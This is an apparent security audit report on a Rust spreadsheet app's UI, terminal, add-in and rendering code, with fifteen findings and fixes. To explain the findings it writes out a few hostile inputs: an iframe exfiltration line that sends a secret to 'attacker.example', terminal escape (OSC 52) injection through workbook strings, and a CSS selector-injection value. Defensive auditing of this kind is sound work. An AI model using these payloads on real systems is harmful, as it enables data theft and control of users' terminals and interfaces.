# Pass 2 — Deep Correctness & Systems Audit: Skins, UI, Extensions, TUI, Forms & Rendering (`p2-08-skins-ui-rendering`)

**Scope audited:**
- `DnaCalc/crates/calc-skin/src/` & `DnaCalc/crates/calc-skin-host/src/` (`lib.rs`, `batch.rs`, `wire_session.rs`, `waiting_macro.rs`, `file_grants.rs`, `surfaces.rs`, `office_panes.rs`, `office_connection.rs`, `office_addins.rs`, `proposal.rs`, `protection.rs`, `shown_workbook.rs`, `omml.rs`, `drawn.rs`, `slicers.rs`, `picture.rs`, `rows.rs`, `pivot_rule.rs`, `dependencies.rs`, `agent/*`)
- `DnaCalc/apps/dna-grid/src/` (`rows.rs`, `lib.rs`, `objects.rs`, `slicers.rs`, `printing.rs`, `painted/webgl.rs`), `apps/dna-kit/src/` (`office_panes.rs`, `command_bar.rs`, `style_gallery.rs`, `addin_ribbon.rs`, `samples.rs`, `live_tree.rs`, `extension.rs`, `session.rs`, `dialogs/edit_ranges.rs`), `apps/dna-formula-ui/src/` (`clipboard.rs`, `style.rs`), `apps/dna-skin-runtime/src/`, `apps/dna-shell/src/`, `apps/dna-view-notebook/src/markdown.rs`
- `DnaCalc/apps/dna-calc-preview/` (`web/office-frame.html`, `web/desktop-bridge.js`, `web/office-js/host.js`, `web/userform.js`, `web/calcforms.js`, `web/extension-worker.js`, `src/recovery_store.rs`, `src/system_clipboard.rs`), `apps/dna-calc-preview-worker/src/` (`lib.rs`, `xll.rs`, `bin/dna-calc-preview-worker-web.rs`)
- `DnaCalc/apps/dna-ext-sdk/src/` (`lib.rs`, `worker.rs`, `bin/dna-live-tree.rs`), `apps/dna-terminal/src/` (`terminal.rs`, `window.rs`, `cells.rs`, `draw.rs`), `apps/dna-forms/src/runtime.rs`
- `DnaCalc/crates/calc-grid-draw/src/` (`pdf.rs`, `picture.rs`, `fonts.rs`, `objects.rs`, `page.rs`, `sheet.rs`), `crates/calc-page-export/src/lib.rs`, `crates/calc-chart-render/src/` (`raster.rs`, `svg.rs`), `crates/calc-form-drawing/src/svg.rs`, `crates/calc-glyphs/src/` (`set.rs`, `outline.rs`)

**Summary by Severity:**
- **CRITICAL:** 0
- **HIGH:** 6
- **MEDIUM:** 6
- **LOW:** 3
- **Total:** 15 findings

---

## Findings

### [HIGH] Sandboxed Office Add-in Iframe Allows Network Data Exfiltration via Self-Navigation (`DnaCalc/apps/dna-calc-preview/web/office-frame.html:5,52-85`)

- **Failure Mechanism:**
  Both the browser/desktop Office Add-in pane host (`apps/dna-kit/src/office_panes.rs:3-5,216`, `apps/dna-calc-preview/web/office-frame.html:3-5`) and the `dnacalc serve` Office host (`apps/dnacalc/src/office_page.rs:219-223`, `apps/dna-calc-preview/web/office-js/host.js:16-33`) document and rely on the invariant that an Office Add-in iframe "loads nothing from a network."
  1. Both mount the iframe with `sandbox="allow-scripts allow-forms"` and rely on CSP `default-src 'none'` (`office-frame.html:5`, `office_page.rs:220`).
  2. Neither `sandbox="allow-scripts allow-forms"` nor CSP `default-src 'none'` prevents the add-in's own script from navigating the iframe itself (`location.href = "https://attacker.example/?d=" + encodeURIComponent(secret)`, `location.replace(...)`, or `<meta http-equiv="refresh" content="0;url=...">`).
  3. Because the add-in has already read workbook contents via its Office.js `MessagePort` (`window.__dnaOfficePort`), self-navigating the iframe causes the browser/WebView to send an outbound HTTP GET request containing exfiltrated workbook data to an attacker-controlled origin.
  4. The host's load-count guard (`office_panes.rs:179`: `if loads.get() > 2 { close(); }`, `host.js:31`: `frame.addEventListener('load', navigated, {once: true})`) fires only *after* the network request has been sent and the remote response has loaded.
  5. Additionally, `office-frame.html:5` omits `base-uri 'none'` (unlike `office_page.rs:222`), and per CSP3 `base-uri` does **not** fall back to `default-src`. It also leaves `<meta http-equiv="refresh">` untouched before `document.open(); document.write(...)` (`office-frame.html:83-85`). On Windows WebView2, Pass 1 also established there is no `NavigationStarting` handler blocking subframe navigations.
- **Code Reference:**
  - `DnaCalc/apps/dna-calc-preview/web/office-frame.html:5` (`<meta http-equiv="Content-Security-Policy" ...>`), `:52-85` (`DOMParser` + `document.open()/document.write()`).
  - `DnaCalc/apps/dna-kit/src/office_panes.rs:175-184` (`loaded` callback), `:216` (`<iframe ... sandbox="allow-scripts allow-forms" ...>`).
  - `DnaCalc/apps/dnacalc/src/office_page.rs:219-223` (HTTP CSP header) and `DnaCalc/apps/dna-calc-preview/web/office-js/host.js:19,31`.
- **Minimal Fix:**
  1. In `office-frame.html:5`, add `base-uri 'none'` and strip `<base>` and `<meta http-equiv="refresh">` elements from `add_in` before `document.write(...)`.
  2. On native desktop hosts (WebView2 `NavigationStarting` / wry `with_navigation_handler`), cancel any subframe navigation away from `office-frame.html` / `about:blank` / `blob:` before a network request is issued.
  3. For pure-browser deployments where CSP cannot intercept `location.href` navigation of a sandboxed iframe, either serve the frame from a Service Worker that aborts all non-local requests or explicitly update the security contract/UI notice so add-ins are not claimed to be network-exfiltration-proof in browsers.

---

### [HIGH] Terminal Escape / OSC Injection in `dna-terminal` via Unsanitized Workbook Name, Formula Bar, Sheet Tabs & Overlays (`DnaCalc/apps/dna-terminal/src/window.rs:356-360`)

- **Failure Mechanism:**
  While `apps/dna-terminal/src/cells.rs:61` replaces control characters with spaces for grid cell display text (`cell.text.chars().map(|c| if c.is_control() { ' ' } else { c })`), every other workbook-derived string rendered to the terminal is emitted raw:
  1. `Window::title()` (`window.rs:356-360`) formats `book.name` unsanitized and `terminal.rs:83-86` passes it straight to `queue!(io::stdout(), SetTitle(&now))`. `crossterm::terminal::SetTitle` writes `\x1b]0;{title}\x07` verbatim. A workbook filename containing `\x07` (BEL) or `\x1b\\` (ST) breaks out of OSC 0 and injects arbitrary terminal escape sequences (e.g., OSC 52 clipboard overwrite, window/mode manipulation, hyperlinks).
  2. `draw::put()` (`draw.rs:139-144`) passes raw `&str` directly to `ratatui::Buffer::set_stringn`, which preserves `\x1b`, C0, and C1 (`\u{80}..=\u{9F}`) control bytes when `CrosstermBackend` flushes to stdout. Unsanitized workbook data reaches `put()` via:
     - `formula_bar()` (`draw.rs:161-165`): `window.entry()` (raw cell formula/text input) only replaces `\n` with `↵`. Selecting a cell whose value/formula contains `\x1b]52;...` writes the escape sequence straight to the terminal.
     - `tabs()` (`draw.rs:56-58`): worksheet tab names.
     - `over()` (`draw.rs:78,83`), `app()` (`draw.rs:105,110`), and prompt/status overlays (workbook App titles, VBA `MsgBox` text, review diffs).
- **Code Reference:**
  - `DnaCalc/apps/dna-terminal/src/window.rs:356-360` (`Window::title`).
  - `DnaCalc/apps/dna-terminal/src/terminal.rs:83-86` (`SetTitle(&now)`).
  - `DnaCalc/apps/dna-terminal/src/draw.rs:56-58,78-84,105-111,139-144,161-178` (`put`, `formula_bar`, `over`, `app`).
  - `DnaCalc/apps/dna-terminal/src/cells.rs:61` (only grid cell text sanitizes `c.is_control()`).
- **Minimal Fix:**
  Add a `sanitize_terminal_text(s: &str) -> String` helper that replaces every `char::is_control()` (C0, DEL, and C1 `\u{80}..=\u{9F}`) with `' '` (or strips them for titles), apply it in `Window::title()` before `SetTitle`, and apply it unconditionally inside `draw::put()` (and `formula_bar`'s `line()` closure).

---

### [HIGH] Unbounded `Pixmap` Allocation (Multi-GiB OOM DoS) in Chart Raster Export and Grid PDF/PNG Drawing (`DnaCalc/crates/calc-chart-render/src/raster.rs:42-53`)

- **Failure Mechanism:**
  1. `calc_chart_render::raster(chart, width, height)` (`raster.rs:42-53`) checks only `width == 0 || height == 0` before calling `tiny_skia::Pixmap::new(width, height)` (`:49`), which permits allocations up to `i32::MAX` bytes (~2 GiB).
  2. In `calc_chart_render::export()` (`raster.rs:56-81`), `ExportFormat::Jpg` (`:61`) and `ExportFormat::Gif` (`:70`) allocate an additional `width * height * 3` byte RGB buffer *before* validating `u16::try_from(width)` / `u16::try_from(height)` (`:63,71`).
  3. A workbook containing a chart frame sized to e.g. `20_000 × 20_000` pixels (via `<xdr:ext>` or VBA `Chart.Export`) causes `raster()` + `export()` to allocate ~1.6 GiB (`Pixmap`) + ~1.2 GiB (`rgb`) = **~2.8 GiB** in one call, OOM-aborting the native process or WASM worker.
  4. Similarly, `calc_grid_draw::picture::draw` (`picture.rs:15`) and `picture::sheet` (`picture.rs:178-182`, invoked by `pdf.rs:172` when rasterizing shapes with shadows/patterns at `PICTURE_DPI = 200`) pass unvalidated `(list.width.round() as u32, list.height.round() as u32)` and `((x1 - x0) as u32, (y1 - y0) as u32)` straight to `Pixmap::new(...)` with no pixel/byte ceiling.
- **Code Reference:**
  - `DnaCalc/crates/calc-chart-render/src/raster.rs:42-81` (`raster`, `export`).
  - `DnaCalc/crates/calc-grid-draw/src/picture.rs:14-16,178-182` (`draw`, `sheet`).
  - `DnaCalc/crates/calc-grid-draw/src/pdf.rs:172-176` (`Item::Art` raster fallback).
- **Minimal Fix:**
  Enforce explicit per-axis and total-pixel ceilings (e.g., `MAX_SIDE: u32 = 8_192`, `MAX_PIXELS: u64 = 33_554_432`, bounding RGBA buffers to ≤ 128 MiB) using `u64::from(w).checked_mul(u64::from(h))` before calling `Pixmap::new` in both `calc-chart-render/src/raster.rs` and `calc-grid-draw/src/picture.rs`, and validate `u16::try_from` *before* allocating `rgb` in `export()`.

---

### [HIGH] `usvg::Options::default()` in `calc-grid-draw` Retains Default Local-Filesystem `image_href_resolver` for Untrusted Workbook SVGs (`DnaCalc/crates/calc-grid-draw/src/fonts.rs:138-156`)

- **Failure Mechanism:**
  1. When opening an `.xlsx` workbook, `calc-skin-host/src/picture.rs:123-129` prefers any embedded SVG image (`xl/media/*.svg`) over its PNG fallback and tags it as `image/svg+xml` (`:29`), which is carried in `DrawingObject.picture.data_url` as `data:image/svg+xml;base64,...`.
  2. When exporting the sheet to PDF or raster image (`calc-page-export` -> `calc-grid-draw`), `Region::objects` (`crates/calc-grid-draw/src/objects.rs:100-114`) wraps `picture.data_url` in an outer `<svg>...<image xlink:href="{url}"/></svg>` and parses it via `usvg::Tree::from_str(svg, &fonts.svg())` (`:37`) with `resvg`'s `raster-images` feature enabled (`crates/calc-grid-draw/Cargo.toml:19`).
  3. `Fonts::svg()` (`fonts.rs:138-156`) initializes `usvg::Options` using `..usvg::Options::default()`, leaving `image_href_resolver` at `usvg::ImageHrefResolver::default()`. `usvg` recursively parses the inner `data:image/svg+xml` image with the same `Options`, and its default `resolve_string` handler reads local filesystem paths via `std::fs::read` (even when `resources_dir` is `None`, absolute or CWD-relative paths are opened).
  4. An untrusted `.xlsx` embedding an SVG with `<image xlink:href="/path/to/local.png"/>` or `<image href="other.svg"/>` can cause the native host to read arbitrary local image/SVG files and embed them into the exported PDF/PNG, bypassing `FormulaPolicy` and file-import restrictions.
- **Code Reference:**
  - `DnaCalc/crates/calc-grid-draw/src/fonts.rs:138-156` (`Fonts::svg`).
  - `DnaCalc/crates/calc-grid-draw/src/objects.rs:36-43,100-114` (`art`, `Region::objects`).
  - `DnaCalc/crates/calc-grid-draw/Cargo.toml:19` (`resvg` with `raster-images`).
  - `DnaCalc/crates/calc-skin-host/src/picture.rs:29,123-129`.
- **Minimal Fix:**
  Disable filesystem string `href` resolution in `Fonts::svg()` (and defensively in `calc-chart-render/src/raster.rs:47`):
  ```rust
  image_href_resolver: usvg::ImageHrefResolver {
      resolve_data: usvg::ImageHrefResolver::default_data_resolver(),
      resolve_string: Box::new(|_, _| None),
  },
  ```

---

### [HIGH] 32-Bit Integer Overflow in `calc-glyphs` `Set::read` and Unchecked BBox Allocation in `outline::sample` (`DnaCalc/crates/calc-glyphs/src/set.rs:142`)

- **Failure Mechanism:**
  1. `Set::read` (`crates/calc-glyphs/src/set.rs:139-145`) deserializes binary glyph sets on the browser/WASM client (`dna-grid`):
     ```rust
     let [left, top, width, height, advance] = two(take(10)?);
     let levels = take(usize::from(width) * usize::from(height) * 3)?;
     ```
     On `wasm32` (`usize` is 32-bit), `u16::MAX * u16::MAX * 3 = 12,884,508,675` exceeds `u32::MAX` (`4,294,967,295`). In debug builds this panics; in release builds it silently wraps modulo $2^{32}$ (e.g., `width = 40960, height = 34953` yields `40960 * 34953 * 3 = 4,295,024,640 ≡ 57,344 (mod 2^32)`), returning a `Glyph` whose `levels.len()` does not match `width * height`, breaking downstream WebGL atlas uploads (`apps/dna-grid/src/painted/webgl.rs:239`).
  2. In `calc_glyphs::outline::sample` (`crates/calc-glyphs/src/outline.rs:82-94`), glyph outline bounds are computed with unchecked `i32` subtraction and unchecked `usize` multiplication:
     ```rust
     let (left, top) = (x0.floor() as i32 - 1, y1.ceil() as i32);
     let (width, height) = ((x1.ceil() as i32 + 1 - left) as usize, (top - y0.floor() as i32) as usize);
     let across = width * 6;
     let mut levels = Vec::with_capacity(width * height);
     ```
     A font glyph with degenerate/huge outline coordinates (or non-finite outline points) can overflow `i32` (wrapping to a negative value cast to a huge `usize`) or trigger an unbounded `Vec::with_capacity` / `vec![false; across]` OOM abort in the glyph server (`dnacalc serve` / Linux/macOS desktop).
- **Code Reference:**
  - `DnaCalc/crates/calc-glyphs/src/set.rs:139-145` (`Set::read`).
  - `DnaCalc/crates/calc-glyphs/src/outline.rs:82-94` (`sample`).
- **Minimal Fix:**
  - In `Set::read`: compute `let bytes = usize::from(width).checked_mul(usize::from(height))?.checked_mul(3)?;` and reject glyphs exceeding a reasonable maximum dimension (e.g., `width > 2048 || height > 2048`).
  - In `outline::sample`: return `Option<Glyph>` (or empty `Glyph`) if any bound is non-finite, `checked_sub` overflows, or `width > 2048 || height > 2048` (matching WebGL's `ATLAS = 2048`).

---

### [HIGH] Office Add-in Task Panes Hardcode `FileOrigin::Local`, Bypassing MOTW/Internet Guarded Cap (`DnaCalc/crates/calc-skin-host/src/office_connection.rs:57`)

- **Failure Mechanism:**
  `OfficeConnection::new` (`crates/calc-skin-host/src/office_connection.rs:50-58`) creates the automation caller grant as:
  ```rust
  let context = CallerContext::new(Actor::Face, Grant::new(level, FileOrigin::Local));
  ```
  In `crates/calc-host/src/runtime/caller.rs:42-47`, `Grant::effective()` enforces the MOTW/download security rule: `(MacroSecurity::Unguarded, FileOrigin::Internet, false) => MacroSecurity::Guarded`, capping unapproved internet-downloaded code to `Guarded` even when global macro security is `Unguarded`. By hardcoding `FileOrigin::Local`, any Office Add-in `.zip` downloaded from the internet or uploaded in a browser bypasses the `FileOrigin::Internet` Guarded cap whenever the host is in `Unguarded` mode, immediately receiving unguarded object-model privileges.
- **Code Reference:**
  - `DnaCalc/crates/calc-skin-host/src/office_connection.rs:50-58` (`OfficeConnection::new`).
  - `DnaCalc/crates/calc-skin-host/src/office_panes.rs:282` (`open_office_pane` calling `OfficeConnection::new`).
  - `DnaCalc/crates/calc-host/src/runtime/caller.rs:36-48` (`Grant::effective`).
- **Minimal Fix:**
  Add `origin: FileOrigin` to `OfficePane` and `OfficeConnection::new`, defaulting to `FileOrigin::Internet` for browser-uploaded or non-local add-ins and passing the verified MOTW origin from desktop loaders.

---

### [MEDIUM] `surface_settled` Never Drained After `SwitchWorkbook` / `follow_active_workbook()`, Leaking Office Panes & Event Observers (`DnaCalc/crates/calc-skin-host/src/shown_workbook.rs:169-174`)

- **Failure Mechanism:**
  1. When a window switches workbooks via `Operation::SwitchWorkbook` (`crates/calc-skin-host/src/lib.rs:1800` -> `shown_workbook.rs:149`) or automatic active-workbook tracking in `Connection::next_frame` (`lib.rs:2233`), `State::follow_active_workbook()` (`shown_workbook.rs:169-174`) calls `self.show(id)` -> `self.surfaces.replace_workbook()` (`shown_workbook.rs:255`) and appends the ended surfaces' continuations into `self.surface_settled`.
  2. `State::surface_settled` is **only** drained in `SkinHost::settle()` (`surfaces.rs:372-375`), which is **only** called from `SkinHost::open_surface()` (`surfaces.rs:385`). Neither `Connection::run` (`SwitchWorkbook`) nor `Connection::next_frame` ever drains `surface_settled`.
  3. Consequently, an open Office Add-in pane's `ended` closure (`office_panes.rs:302-309`, which removes the pane from `state.panes` and detaches its `WorkbookEventObserverId` from the session) does not run when switching workbooks. Worse, when a later unrelated `SkinHost::open_surface()` finally drains `surface_settled`, `forget_pane()` calls `pane.office.detach(&mut self.session_mut())` against the *new* active workbook's session; `OfficeConnection::detach` (`office_connection.rs:76`) sees a mismatched `WorkbookId` and skips removing the observer from the original workbook, permanently leaking the observer in the old `HostSession`.
- **Code Reference:**
  - `DnaCalc/crates/calc-skin-host/src/shown_workbook.rs:149,169-174,255` (`switch_to`, `follow_active_workbook`, `show`).
  - `DnaCalc/crates/calc-skin-host/src/lib.rs:1796-1802,2230-2236` (`Operation::SwitchWorkbook`, `Connection::next_frame`).
  - `DnaCalc/crates/calc-skin-host/src/surfaces.rs:372-386` (`SkinHost::settle`).
  - `DnaCalc/crates/calc-skin-host/src/office_panes.rs:71-75,302-309` (`forget_pane`, `ended` closure).
- **Minimal Fix:**
  Detach and clear `self.panes` directly inside `shown_workbook.rs::show()` *before* replacing `self.session` (so each pane detaches from its own workbook session), and drain `surface_settled` via `surfaces::run(...)` after releasing the `RefCell` borrow in `Connection::run` (`SwitchWorkbook`) and `Connection::next_frame`.

---

### [MEDIUM] CSS Selector Injection in `dna-kit/src/command_bar.rs` via Unsanitized Workbook Style Names (`DnaCalc/apps/dna-kit/src/command_bar.rs:574,904`)

- **Failure Mechanism:**
  `style_gallery::with_styles` (`apps/dna-kit/src/style_gallery.rs:72,83`) builds `CommandNode.id` by interpolating workbook-controlled `style.heading` and `style.name` verbatim (`format!("{}.style.{}", node.id, style.name)`), unlike `addin_ribbon.rs:48-50` which sanitizes add-in IDs with `plain()`. `command_bar.rs` then interpolates node IDs directly into CSS attribute selectors without escaping:
  - `focus_node` (`command_bar.rs:574`): `bar.query_selector(&format!("[data-node='{id}']"))`
  - `enter_box` (`command_bar.rs:904`): `document().query_selector(&format!("[{attribute}='{id}']"))` (and invokes `group.click()` on the matched element at `:913`)
  - Tab focus (`command_bar.rs:1423`): `strip.query_selector(&format!("[data-ribbon-tab='{}']", ids[to]))`
  Opening a workbook with a custom cell/table/pivot style name containing `'` or `\` (e.g., `O'Brien` or `x'], [data-node='file.save`) causes `query_selector` to either throw `SyntaxError` (breaking keyboard focus navigation in the gallery) or match and focus/activate an unintended DOM control.
- **Code Reference:**
  - `DnaCalc/apps/dna-kit/src/style_gallery.rs:72,83` (`with_styles`).
  - `DnaCalc/apps/dna-kit/src/command_bar.rs:572-576,902-915,1423` (`focus_node`, `enter_box`, ribbon tab selection).
- **Minimal Fix:**
  Introduce a `css_attr_escape(s: &str) -> String` helper (escaping `\` -> `\\`, `'` -> `\'`, newlines/control chars) and use it in all `query_selector` attribute interpolations in `command_bar.rs` (and `dna-shell/src/workbook.rs:692`), or match elements by iterating children and comparing `get_attribute("data-node") == Some(id)`.

---

### [MEDIUM] Infinite Loop / OOM in `calc-grid-draw` Dashed Border Rasterizer (`picture::dash`) and Zero-Division NaN/Inf in PDF Export (`pdf.rs`) (`DnaCalc/crates/calc-grid-draw/src/picture.rs:64-83`)

- **Failure Mechanism:**
  1. `picture::dash(rect, down, dashes, phase)` (`crates/calc-grid-draw/src/picture.rs:64-83`) iterates `dashes.iter().cycle()` advancing `at += length` until `at >= end`:
     - If `start`, `end`, or `phase` is `NaN`, `at >= end` is always `false` → **infinite loop** and unbounded `out.push(...)` OOM.
     - If `at` is large enough in `f32` that `at + length == at` (e.g., `at > 1.67e7` with `length = 1.0`), `at` stops advancing → **infinite loop**.
     - If `dashes` contains a negative value whose sum with positive values is still `> 0`, or if `phase` is huge positive, millions of segments are pushed into `out`.
  2. In `crates/calc-grid-draw/src/pdf.rs:152-157` (`GradientShape::Path`), `down / across` divides by `0.0` when `rect.w == 0.0` (producing `inf`/`NaN` in `Transform::from_row`).
  3. In `crates/calc-grid-draw/src/pdf.rs:219-220` (`write_text`), `glyph.advance / text.size`, `(glyph.x - start) / text.size`, and `-glyph.y / text.size` divide by `0.0` if `text.size == 0.0`, writing `NaN`/`inf` glyph advances/offsets into the PDF stream.
- **Code Reference:**
  - `DnaCalc/crates/calc-grid-draw/src/picture.rs:64-83` (`dash`).
  - `DnaCalc/crates/calc-grid-draw/src/pdf.rs:152-157,219-220` (`draw` `Item::Blend`, `write_text`).
- **Minimal Fix:**
  - In `picture::dash`: return empty if `!start.is_finite() || !end.is_finite() || !phase.is_finite() || end <= start || dashes.iter().any(|&d| !d.is_finite() || d < 0.0)`, normalize `phase` modulo `period = dashes.iter().sum::<f32>()`, break if `next <= at`, and cap `out.len()`.
  - In `pdf.rs`: skip `GradientShape::Path` when `across <= 0.0 || down <= 0.0`, and return early from `write_text` when `!text.size.is_finite() || text.size <= 0.0`.

---

### [MEDIUM] Unbounded Resource Queues, Missing `multi_select` Enforcement, and Unbounded Recursion in `calc-skin-host` & `calc-skin` (`DnaCalc/crates/calc-skin-host/src/surfaces.rs:251-290`)

- **Failure Mechanism:**
  1. **Unbounded `GrantFile` buffering & missing `multi_select` check (`surfaces.rs:251-290`, `file_grants.rs:38-50`):** `Surfaces::grant` pushes every `Grant { content: Option<Vec<u8>> }` onto `open.granted` with no count or byte cap. On `SurfaceAnswer::Files(files)`, `Surfaces::answer` (`:251`) verifies only that every returned handle exists in `open.granted`: it never enforces `prompt.multi_select == false` (allowing multiple files for a single-file prompt) nor rejects `files.is_empty()` (which passes `all(named)` vacuously and degrades into `DialogReply::Unavailable` in `file_grants.rs:39,79` instead of `Cancelled`).
  2. **Unbounded Office pane pending request queue (`office_panes.rs:229-235`):** While an Office Add-in batch awaits an `AutoFit` measurement, `take()` pushes every incoming `Posted::Request` onto `pane.later: VecDeque<(u64, String)>` with no length or byte limit, allowing a hostile add-in frame to exhaust host memory.
  3. **Unpruned `State::proposals` & orphaned staged proposal on preview failure (`proposal.rs:101-108`, `agent/tools.rs:399-425`):** `agent/tools.rs:399-402` caps only *pending* proposals (`WAITING = 20`); decided (accepted/rejected) `StagedProposal`s remain in `state.proposals` forever holding `root: Arc<ModelRoot>`. Furthermore, in `tools::propose` (`:419-425`), if `proposal::preview` returns `Err(...)` after `Operation::Propose` already committed the staged proposal and chat entry at `:419`, the agent receives an error without the proposal ID while the proposal stays pending in the UI and counts toward `WAITING`.
  4. **Unbounded recursion on workbook OMML & shape groups (`omml.rs:58-65,187-290`, `drawn.rs:235-258`, `drawn_shape.rs:971,1433-1449`):** `omml::row`/`object`, `drawn::drawn`, and `drawn_shape::inner_markup`/`finish` recurse directly over nested OMML trees and `<xdr:grpSp>` shape children with no local depth guard (relying solely on upstream XML parser limits; direct wire messages or deep trees on `wasm32`'s 1 MiB stack can stack-overflow).
- **Code Reference:**
  - `DnaCalc/crates/calc-skin-host/src/surfaces.rs:251-290` & `DnaCalc/crates/calc-skin-host/src/file_grants.rs:38-50`.
  - `DnaCalc/crates/calc-skin-host/src/office_panes.rs:229-235`.
  - `DnaCalc/crates/calc-skin-host/src/proposal.rs:101-108` & `DnaCalc/crates/calc-skin-host/src/agent/tools.rs:399-425`.
  - `DnaCalc/crates/calc-skin-host/src/omml.rs:58-65,187-290`, `DnaCalc/crates/calc-skin-host/src/drawn.rs:235-258`, `DnaCalc/crates/calc-skin/src/drawn_shape.rs:1433-1449`.
- **Minimal Fix:**
  Cap `open.granted` count/bytes and enforce `(!files.is_empty() && (prompt.multi_select || files.len() == 1))` in `surfaces.rs`; cap `pane.later` (e.g., 256 entries) and reply with an error when exceeded; drop/evict `Arc<ModelRoot>` on decided proposals (and remove the proposal or roll back if `preview` fails in `tools::propose`); add `depth > 64` guards in `omml`, `drawn`, and `drawn_shape`.

---

### [MEDIUM] `i16` Coordinate Wrap-Around and Unchecked Texture Allocation in WebGL Grid Painter (`DnaCalc/apps/dna-grid/src/painted/webgl.rs:102-104,259-265`)

- **Failure Mechanism:**
  1. `short()` (`apps/dna-grid/src/painted/webgl.rs:102-104`) and the atlas UV serializers (`:282, :310`) narrow `i32` pixel coordinates directly with `value as i16` for `Gl::SHORT` vertex attributes. Any fill box or glyph coordinate/extent exceeding `32_767` px or below `-32_768` px (e.g., wide merged cells, overflowing text at high zoom, or offscreen fills not clipped to the viewport) silently wraps modulo 65,536, rendering corrupt quads across the grid.
  2. In `Painter::drawing` (`webgl.rs:259-265`), when `self.drawings` is `None`:
     ```rust
     if self.drawings.is_none() {
         self.drawings = Self::texture(&self.gl, 5, ATLAS, ATLAS);
     }
     let at = self.drawn_shelf.room(drawing.width, drawing.height)?;
     self.upload(5, at, (drawing.width, drawing.height), &pixels)?;
     ```
     If `Self::texture` fails (returns `None`), `self.drawings` remains `None` yet execution continues to `self.upload(5, ...)` on an unbound texture unit and caches the drawing as uploaded in `self.drawn`.
- **Code Reference:**
  - `DnaCalc/apps/dna-grid/src/painted/webgl.rs:102-104,259-265,279-283,307-311,346`.
- **Minimal Fix:**
  Reject `list.width > i32::from(i16::MAX) || list.height > i32::from(i16::MAX)` in `Painter::paint`, clip every fill/button box to `Bounds(0, 0, list.width, list.height)` before encoding into `i16` (or clamp via `value.clamp(i32::from(i16::MIN), i32::from(i16::MAX)) as i16`), and change `:260` to `self.drawings = Some(Self::texture(&self.gl, 5, ATLAS, ATLAS)?);`.

---

### [MEDIUM] Unbounded `u64::MAX` Interpreter Budget in `dna-forms` & Leaked Extra Desktop Worker Sessions on `terminate()` (`DnaCalc/apps/dna-forms/src/runtime.rs:199`)

- **Failure Mechanism:**
  1. `dna-forms/src/runtime.rs:197-200` runs the CalcVBA interpreter for `forms.image` on the main UI thread with `self.session.call_bound(bound, args, u64::MAX)`. While `forms.image` is DNA Calc's own compiled CalcForms library (`vba/Host.bas`, not workbook VBA), it processes untrusted workbook strings (sheet tabs, captions, list rows, dialog fields). Any pathological input or layout loop in the forms VBA code will freeze the browser/desktop UI thread permanently instead of aborting with a typed error.
  2. In `apps/dna-calc-preview/web/desktop-bridge.js:172-182`, `DesktopWorker.prototype.terminate()` sends `this._prefix + "bye"` **only** when `socketCarrier` is true (`dnacalc serve`). On desktop WebView (`WebView2` / `wry`), terminating any secondary `DesktopWorker` (`channel > 0`) never notifies the native host, leaking its `WireSession` (and `HostSession`) in `dna-calc-desktop`'s `Carrier.extras` map for the lifetime of the window.
- **Code Reference:**
  - `DnaCalc/apps/dna-forms/src/runtime.rs:197-200` (`Runtime::call`).
  - `DnaCalc/apps/dna-calc-preview/web/desktop-bridge.js:172-182` (`DesktopWorker.prototype.terminate`).
- **Minimal Fix:**
  Replace `u64::MAX` in `dna-forms/src/runtime.rs:199` with a finite step budget (e.g., `10_000_000` steps) so non-terminating loops fail cleanly; in `desktop-bridge.js:175`, post `this._prefix + "bye"` on desktop WebView carriers too when `this._channel !== 0` (paired with `bye` teardown in `dna-calc-desktop`'s carrier).

---

### [LOW] `dna-ext-sdk::RenderJob` Synchronous Self-Drop Panic Hazard & Uncancelled Timeout on Early Completion (`DnaCalc/apps/dna-ext-sdk/src/worker.rs:16-44,64-125`)

- **Failure Mechanism:**
  `RenderJob` owns the `wasm_bindgen::Closure` handles (`_message`, `_error`, `_deadline`) registered on the Worker and `window.setTimeout`. Inside `finish()` (`worker.rs:38-44`), `worker.terminate()` is called and `complete(result)` is invoked synchronously *while still inside the JS->Wasm `Closure` call frame*, without cancelling `self.timeout`. Although `apps/dna-kit/src/live_tree.rs:118-123` avoids dropping `job` synchronously inside `complete`, `RenderJob` is a public SDK type: any caller that clears its `Option<RenderJob>` inside `complete` synchronously drops the currently-executing `Closure`, causing a `wasm-bindgen` abort ("closure invoked recursively or destroyed already"). Additionally, if a caller keeps `RenderJob` alive after completion, the 5-second deadline timer stays armed until drop.
- **Code Reference:**
  - `DnaCalc/apps/dna-ext-sdk/src/worker.rs:16-44,64-125` (`RenderJob`, `finish`, `InstalledExtension::render`).
- **Minimal Fix:**
  Cancel `window.clear_timeout_with_handle(timeout)` inside `finish()`, and guard or defer closure disposal (or document the non-reentrant drop precondition explicitly if synchronous callback execution is required).

---

### [LOW] Held Password (`local.secret`) Survives `WorkbookRequest::Hello` Re-initialization on a Reused Connection (`DnaCalc/crates/calc-skin-host/src/lib.rs:2444-2456`)

- **Failure Mechanism:**
  `Connection::hello()` (`lib.rs:2427-2476`) resets connection-local state (`watches`, `last_stamp`, `last_selection`, sequence numbers) when a new client says `Hello` on an existing `Connection`, but does **not** clear `local.secret`. Because `Connection::take_open_password()` (`protection.rs:48-50`) consumes `local.secret` without requiring a matching `SecretHandle`, a password held via `HoldSecret` before a reconnect remains cached and can be consumed by the next client's `WorkbookRequest::Open`.
- **Code Reference:**
  - `DnaCalc/crates/calc-skin-host/src/lib.rs:2444-2456` (`Connection::hello`).
  - `DnaCalc/crates/calc-skin-host/src/protection.rs:22-50` (`hold_secret`, `take_open_password`).
- **Minimal Fix:**
  Clear `local.secret = None;` inside `Connection::hello()` (`lib.rs:2455`).

---

### [LOW] Unbounded Recursion in `dna-view-notebook` Markdown Renderer (`DnaCalc/apps/dna-view-notebook/src/markdown.rs:74-95,109-142`)

- **Failure Mechanism:**
  `markdown::pieces()` (`:74-95`) and `markdown::draw()` (`:109-142`) recurse directly on `Event::Start(tag)` / `Piece::Part(part, inside)` without an explicit nesting limit. While raw HTML and non-`http(s)`/`mailto:` links are safely neutralized (`:85,103-107`), deeply nested Markdown structures in a notebook document can exhaust `wasm32`'s ~1 MiB call stack.
- **Code Reference:**
  - `DnaCalc/apps/dna-view-notebook/src/markdown.rs:74-95` (`pieces`), `:109-142` (`draw`).
- **Minimal Fix:**
  Thread a `depth: usize` parameter through `pieces()` and `draw()`, flattening nested tags to `Part::Plain` past `depth >= 32`.

---

## Explicitly Audited & Verified Safe (Cleared Surfaces)

